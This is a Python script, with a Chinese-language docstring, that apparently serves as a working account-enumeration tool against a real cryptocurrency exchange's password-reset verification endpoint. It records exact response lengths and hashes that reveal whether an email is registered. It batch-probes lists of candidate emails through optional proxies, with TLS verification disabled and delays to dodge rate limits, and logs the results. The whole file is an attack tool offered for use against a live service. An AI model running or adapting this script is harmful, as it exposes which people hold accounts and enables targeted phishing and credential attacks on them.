#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Bitunix auth-v2 找回密码 check_code —— 匿名账号存在性 oracle

目标: POST https://api.bitunix.com/auth-v2/api/v2/auth/reset_password/check_code

原理
----
/auth-v2 的找回密码验证码校验端点不校验任何登录态/图验/Token，且响应按
「邮箱是否已注册」两态稳定分叉：

  已注册 : 200 / 88B  / sha256[:16]=302c24ff90e2e900
           {"code":"2","msg":"Parameter error","data":null,
            "fullCode":"USC_AUWT_2","success":false}
  未注册 : 200 / 173B / sha256[:16]=39577a93aab92738
           {"code":"170003","msg":"Account information does not match or is in an
            abnormal state, please check and try again.",
            "fullCode":"USC_AUWT_170003","success":false}

v1 同名端点 /auth-web/api/public/auth/reset-password/check-code/v3 对存在/不存在
逐字节同形（103B / be730a413fa1098f / "[showId]: showId can't be null"），
故该分叉是 auth-v2 独有。

能力边界
--------
仅泄露邮箱注册状态；不返回 uid/昵称/2FA 状态，不签发 reset 令牌，
不能重置账号、不能取会话。

用法
----
python bitunix_authv2_checkcode_oracle.py --registered me@example.com --unregistered new@mail.tm
python bitunix_authv2_checkcode_oracle.py --emails candidates.txt --out results.jsonl

前置
----
无账号/无 Cookie/无 Token；本机有 TUN/全局代理时 trust_env=False，
另可 --proxy 显式指定；逐发间隔默认 1.5s，遇 429/10146 请退避。
"""
import argparse
import hashlib
import json
import sys
import time

import requests

BASE = "https://api.bitunix.com"
URL_V2 = BASE + "/auth-v2/api/v2/auth/reset_password/check_code"
URL_V1 = BASE + "/auth-web/api/public/auth/reset-password/check-code/v3"

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# 已知指纹（2026-11-09 实测）
FP_REGISTERED = (88, "302c24ff90e2e900", "2")
FP_UNREGISTERED = (173, "39577a93aab92738", "170003")


def new_session(proxy=None):
    s = requests.Session()
    s.trust_env = False
    s.verify = False
    s.headers.update({"User-Agent": UA, "Accept": "application/json",
                      "Content-Type": "application/json"})
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def probe(s, url, email):
    r = s.post(url, json={"email": email, "loginType": "email", "code": "000000"},
               timeout=20)
    raw = r.content
    sha16 = hashlib.sha256(raw).hexdigest()[:16]
    try:
        j = r.json()
        code = str(j.get("code"))
        msg = str(j.get("msg"))
    except Exception:
        j, code, msg = None, "?", raw[:120].decode("utf-8", "replace")
    return {"http": r.status_code, "len": len(raw), "sha16": sha16,
            "code": code, "msg": msg, "json": j}


def verdict(rec):
    """三态判定：registered / not_registered / unknown"""
    if (rec["len"], rec["sha16"], rec["code"]) == FP_REGISTERED:
        return "registered"
    if (rec["len"], rec["sha16"], rec["code"]) == FP_UNREGISTERED:
        return "not_registered"
    # 宽松回退：指纹漂移时只看 code（需人工复核长度/sha）
    if rec["code"] == "2":
        return "registered(loose)"
    if rec["code"] == "170003":
        return "not_registered(loose)"
    return "unknown"


def check(s, email, delay, out, use_v1=False):
    url = URL_V1 if use_v1 else URL_V2
    rec = probe(s, url, email)
    v = verdict(rec) if not use_v1 else "v1-control"
    rec["email"] = email
    rec["verdict"] = v
    print("[%s] %-32s len=%-4d sha16=%s code=%-7s msg=%s" %
          (v, email, rec["len"], rec["sha16"], rec["code"], rec["msg"][:60]))
    if out:
        out.write(json.dumps(rec, ensure_ascii=False) + "\n")
        out.flush()
    return rec


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--registered", help="已注册邮箱（阳性对照）")
    ap.add_argument("--unregistered", help="未注册邮箱（阴性对照，须现场新建）")
    ap.add_argument("--emails", help="批量候选邮箱文件（每行一个）")
    ap.add_argument("--v1-control", action="store_true",
                    help="同时打 v1 同名端点做同形对照")
    ap.add_argument("--proxy", help="如 http://127.0.0.1:21103")
    ap.add_argument("--delay", type=float, default=1.5)
    ap.add_argument("--out", default="bitunix_checkcode_oracle.jsonl")
    a = ap.parse_args()

    emails = []
    if a.registered:
        emails.append(a.registered.strip())
    if a.unregistered:
        emails.append(a.unregistered.strip())
    if a.emails:
        with open(a.emails, "r", encoding="utf-8") as f:
            emails += [x.strip() for x in f if x.strip()]
    if not emails:
        raise SystemExit("need --registered/--unregistered or --emails")

    s = new_session(a.proxy)
    out = open(a.out, "w", encoding="utf-8")
    for i, e in enumerate(emails):
        check(s, e, a.delay, out)
        if i != len(emails) - 1:
            time.sleep(a.delay)
    if a.v1_control:
        print("--- v1 control (expect identical body for both states) ---")
        for e in emails[:2]:
            check(s, e, a.delay, out, use_v1=True)
            time.sleep(a.delay)
    out.close()
    print("[+] results -> %s" % a.out)


if __name__ == "__main__":
    main()